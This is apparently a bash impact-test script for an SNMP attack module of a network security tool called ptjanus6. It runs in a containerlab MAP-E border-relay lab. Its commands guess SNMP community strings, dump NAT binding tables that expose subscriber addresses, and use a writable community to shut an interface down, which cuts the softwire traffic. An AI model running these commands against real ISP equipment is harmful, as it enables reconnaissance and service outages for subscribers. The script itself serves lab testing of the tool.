#!/usr/bin/env bash
# ptjanus6 MAP-E Border Relay MANAGEMENT-PLANE impact test (SNMP / NAT-MIB + NATV2-MIB).
#
# Starts labs/mape/snmp/br_snmp_agent.py on the `br` node (IPv6/UDP 161), stages a live
# CE -> BR -> internet MAP-E softwire flow, and verifies:
#   * snmp-recon             (public + private answer, bogus silent)          [attacker-observable]
#   * snmp-transition-enum   (NAT-MIB 123.1.9 + NATV2-MIB 234.1 + CE IPv6)    [attacker-observable]
#   * snmp-set-abuse         (private SET downs `br0` -> ping dies;           [attacker-observable
#                             public SET refused notWritable)                  + lab-instrumented]
#
# Usage (after `sudo clab deploy -t mape.clab.yml`):  sudo bash impact_snmp.sh
set -uo pipefail

LAB=ptjanus6-mape
P="clab-${LAB}"
on()  { local n=$1; shift; docker exec "${P}-${n}" "$@"; }
onsh(){ local n=$1; shift; docker exec "${P}-${n}" sh -c "$*"; }
onbg(){ local n=$1; shift; docker exec -d "${P}-${n}" "$@"; }
PT="python3 -m ptjanus6"

BR_V6=2001:db8:a::1
CE_MAP_V6=2001:db8:ce00::1
INNER_SRC=198.51.100.5
SERVER_V4=203.0.113.1
CGN_V4=203.0.113.254
FLOW_SPORT=47197

PASS=0; FAIL=0
ok(){ echo "  [PASS] $1"; PASS=$((PASS+1)); }
no(){ echo "  [FAIL] $1"; FAIL=$((FAIL+1)); }

restore_br_softwire(){
  onsh br "ip link set br0 up; ip route replace 198.51.100.0/24 dev br0"
}

echo "== facts =="
BR_MAC=$(on br cat /sys/class/net/eth1/address | tr -d '\r')
echo "  BR/SNMP-agent ${BR_V6} (mac ${BR_MAC})  CE-MAP ${CE_MAP_V6}  inner-src ${INNER_SRC}  server ${SERVER_V4}  CGN ${CGN_V4}"

# Configure a clean live MAP-E softwire datapath CE <-> BR -> internet (without breaking mape.clab.yml defaults).
onsh br "ip -6 tunnel del br0 2>/dev/null; \
         ip -6 tunnel add br0 mode ipip6 remote ${CE_MAP_V6} local ${BR_V6} dev eth1 encaplimit none; \
         ip link set br0 up; sysctl -w net.ipv4.conf.br0.rp_filter=0 >/dev/null; \
         ip route replace 198.51.100.0/24 dev br0; \
         ip -6 route replace 2001:db8:ce00::/40 dev eth1; \
         iptables -t nat -C POSTROUTING -o eth2 -j MASQUERADE 2>/dev/null || iptables -t nat -A POSTROUTING -o eth2 -j MASQUERADE"
onsh ce "ip -6 addr replace ${CE_MAP_V6}/128 dev eth1; \
         ip -6 tunnel del ce0 2>/dev/null; \
         ip -6 tunnel add ce0 mode ipip6 remote ${BR_V6} local ${CE_MAP_V6} dev eth1 encaplimit none; \
         ip link set ce0 up; sysctl -w net.ipv4.conf.ce0.rp_filter=0 >/dev/null; \
         ip addr replace ${INNER_SRC}/32 dev ce0; \
         ip route replace 203.0.113.0/24 dev ce0"

onsh br "pkill -f br_snmp_agent.py 2>/dev/null; true"
onbg br python3 /opt/lab/snmp/br_snmp_agent.py --admin-ifindex 2 --admin-if br0 --verbose
sleep 1.5

# ---------------------------------------------------------------- 0. generate live MAP-E state
echo "== generate real MAP-E state: CE (${INNER_SRC}:${FLOW_SPORT}) -> BR -> internet (${SERVER_V4}) =="
onsh br "conntrack -F 2>/dev/null"
on ce ping -c1 -W2 -I "$INNER_SRC" "$SERVER_V4" >/dev/null 2>&1 || true
on ce python3 -c "
from scapy.layers.inet import IP, UDP
from scapy.layers.dns import DNS, DNSQR
from scapy.sendrecv import send
send(IP(src='${INNER_SRC}', dst='${SERVER_V4}')/UDP(sport=${FLOW_SPORT}, dport=53)/DNS(rd=1, qd=DNSQR(qname='mape-mib.example.com')), verbose=0)
" >/dev/null 2>&1
on ce ping -c2 -W2 -I "$INNER_SRC" "$SERVER_V4" >/dev/null 2>&1
sleep 1
CT_HAVE=$(onsh br "conntrack -L -f ipv4 2>/dev/null | grep -c 'src=${INNER_SRC}' | head -1")
if [ "${CT_HAVE:-0}" -ge 1 ]; then
  ok "real BR conntrack binding(s) present (${CT_HAVE} entr(ies))"
else no "no conntrack binding generated on BR"; fi

# ---------------------------------------------------------------- 1. snmp-recon
echo "== snmp-recon =="
on attacker $PT snmp snmp-recon -i eth1 --attack --i-am-authorized \
   --target "$BR_V6" --agent "$BR_V6" --agent-mac "$BR_MAC" \
   --communities "public,private,cable,cisco" --timeout 4 >/tmp/mape-recon.log 2>&1
sed 's/^/    /' /tmp/mape-recon.log
RECON=$(sed 's/\x1b\[[0-9;]*m//g' /tmp/mape-recon.log)
echo "$RECON" | grep -qE 'community=public' && ok "[attacker-observable] 'public' answered with sysDescr" || no "'public' did not answer"
echo "$RECON" | grep -qE 'community=private' && ok "[attacker-observable] 'private' answered (write community reachable)" || no "'private' did not answer"
echo "$RECON" | grep -qE 'community=(cable|cisco)' && no "bogus community answered" || ok "[attacker-observable] bogus communities silent"

# ---------------------------------------------------------------- 2. snmp-transition-enum
echo "== snmp-transition-enum --mib all (NAT-MIB + NATV2-MIB) =="
on ce python3 -c "
from scapy.layers.inet import IP, UDP
from scapy.layers.dns import DNS, DNSQR
from scapy.sendrecv import send
send(IP(src='${INNER_SRC}', dst='${SERVER_V4}')/UDP(sport=${FLOW_SPORT}, dport=53)/DNS(rd=1, qd=DNSQR(qname='mape-mib.example.com')), verbose=0)
" >/dev/null 2>&1
sleep 0.5
on attacker $PT snmp snmp-transition-enum -i eth1 --attack --i-am-authorized \
   --target "$BR_V6" --agent "$BR_V6" --agent-mac "$BR_MAC" \
   --community public --mib all --max-rows 50 --timeout 4 >/tmp/mape-enum.log 2>&1
sed 's/^/    /' /tmp/mape-enum.log
ENUM=$(sed 's/\x1b\[[0-9;]*m//g' /tmp/mape-enum.log)
assert_in(){ if echo "$ENUM" | grep -qF "$1"; then ok "[attacker-observable] leaked row contains real $2 ($1)";
             else no "leaked rows missing $2 ($1)"; fi; }
assert_in "$INNER_SRC"  "CE inner IPv4"
assert_in "$FLOW_SPORT" "CE inner source port"
assert_in "$CGN_V4"     "BR public CGN IPv4"
assert_in "$SERVER_V4"  "destination IPv4"
assert_in "$CE_MAP_V6"  "CE softwire outer IPv6"
echo "$ENUM" | grep -q "1.3.6.1.2.1.123.1.9" && ok "[attacker-observable] NAT-MIB (123.1.9) dumped" || no "NAT-MIB missing"
echo "$ENUM" | grep -q "1.3.6.1.2.1.234.1"   && ok "[attacker-observable] NATV2-MIB (234.1) dumped" || no "NATV2-MIB missing"

# ---------------------------------------------------------------- 3. snmp-set-abuse
echo "== snmp-set-abuse =="
read_adminstatus(){
  on attacker $PT snmp snmp-transition-enum -i eth1 --attack --i-am-authorized \
     --target "$BR_V6" --agent "$BR_V6" --agent-mac "$BR_MAC" \
     --community public --base-oid "1.3.6.1.2.1.2.2.1.7" --max-rows 5 --timeout 4 2>/dev/null \
   | sed 's/\x1b\[[0-9;]*m//g' \
   | sed -n 's/.*1\.3\.6\.1\.2\.1\.2\.2\.1\.7\.2 = \([0-9][0-9]*\).*/\1/p' | head -1
}

PRE_ADMIN=$(read_adminstatus)
PRE_PING=$(on ce ping -c2 -W2 -I "$INNER_SRC" "$SERVER_V4" 2>&1 | grep -oE '[0-9]+ received' | grep -oE '^[0-9]+')
echo "  [attacker-observable] pre-SET ifAdminStatus.2=${PRE_ADMIN:-?} ; [lab-instrumented] CE ping=${PRE_PING:-0}/2"

on attacker $PT snmp snmp-set-abuse -i eth1 --attack --i-am-authorized \
   --target "$BR_V6" --agent "$BR_V6" --agent-mac "$BR_MAC" \
   --community private --oid "1.3.6.1.2.1.2.2.1.7.2" --value 2 --vtype int --timeout 4 \
   >/tmp/mape-set-priv.log 2>&1
sed 's/^/    /' /tmp/mape-set-priv.log
if grep -qiE 'accepted|error-?status 0|noError' /tmp/mape-set-priv.log; then
  ok "[attacker-observable] private SET ACCEPTED (error-status 0)"
else no "private SET not accepted"; fi

sleep 1
POST_ADMIN=$(read_adminstatus)
if [ "${PRE_ADMIN:-1}" = "1" ] && [ "${POST_ADMIN:-0}" = "2" ]; then
  ok "[attacker-observable] follow-up GETBULK confirms ifAdminStatus.2 flipped 1->2"
else no "follow-up read did not confirm flip (pre=${PRE_ADMIN:-?} post=${POST_ADMIN:-?})"; fi

POST_PING=$(on ce ping -c2 -W2 -I "$INNER_SRC" "$SERVER_V4" 2>&1 | grep -oE '[0-9]+ received' | grep -oE '^[0-9]+')
POST_LINK=$(onsh br "ip link show br0 | head -1")
if ! echo "$POST_LINK" | grep -qE '<[^>]*\bUP\b[^>]*>' && [ "${PRE_PING:-0}" -ge 1 ] && [ "${POST_PING:-0}" -eq 0 ]; then
  ok "[lab-instrumented] br0 admin-DOWN and CE->internet ping dropped ${PRE_PING}/2 -> ${POST_PING}/2"
else no "lab-instrumented DoS check failed (link=${POST_LINK} ping=${POST_PING:-0})"; fi

restore_br_softwire; sleep 0.5
on attacker $PT snmp snmp-set-abuse -i eth1 --attack --i-am-authorized \
   --target "$BR_V6" --agent "$BR_V6" --agent-mac "$BR_MAC" \
   --community public --oid "1.3.6.1.2.1.2.2.1.7.2" --value 2 --vtype int --timeout 4 \
   >/tmp/mape-set-pub.log 2>&1
sed 's/^/    /' /tmp/mape-set-pub.log
if grep -qiE 'refused|notWritable|error-?status 17|error-?status [1-9]' /tmp/mape-set-pub.log; then
  ok "[attacker-observable] public (RO) SET REFUSED (non-zero error-status)"
else no "public SET not refused"; fi

REF_ADMIN=$(read_adminstatus)
if [ "${REF_ADMIN:-0}" = "1" ]; then
  ok "[attacker-observable] follow-up read shows ifAdminStatus.2 unchanged (1)"
else no "follow-up read changed unexpectedly (${REF_ADMIN:-?})"; fi

onsh br "pkill -f br_snmp_agent.py 2>/dev/null; true"; restore_br_softwire
# Restore ce0 to mape.clab.yml's default state so subsequent impact.sh runs stay order-independent.
onsh ce "ip -6 tunnel del ce0 2>/dev/null; ip -6 addr del ${CE_MAP_V6}/128 dev eth1 2>/dev/null; \
         ip -6 tunnel add ce0 mode ipip6 remote ${CE_MAP_V6} local 2001:db8:a::2 dev eth1 encaplimit none; \
         ip link set ce0 up; sysctl -w net.ipv4.conf.ce0.rp_filter=0 >/dev/null"
onsh br "ip route del 198.51.100.0/24 dev br0 2>/dev/null; ip -6 route del 2001:db8:ce00::/40 dev eth1 2>/dev/null; \
         iptables -t nat -D POSTROUTING -o eth2 -j MASQUERADE 2>/dev/null; true"

echo ""
echo "==================== MAP-E SNMP IMPACT RESULTS: ${PASS} passed, ${FAIL} failed ===================="
exit $(( FAIL > 0 ? 1 : 0 ))
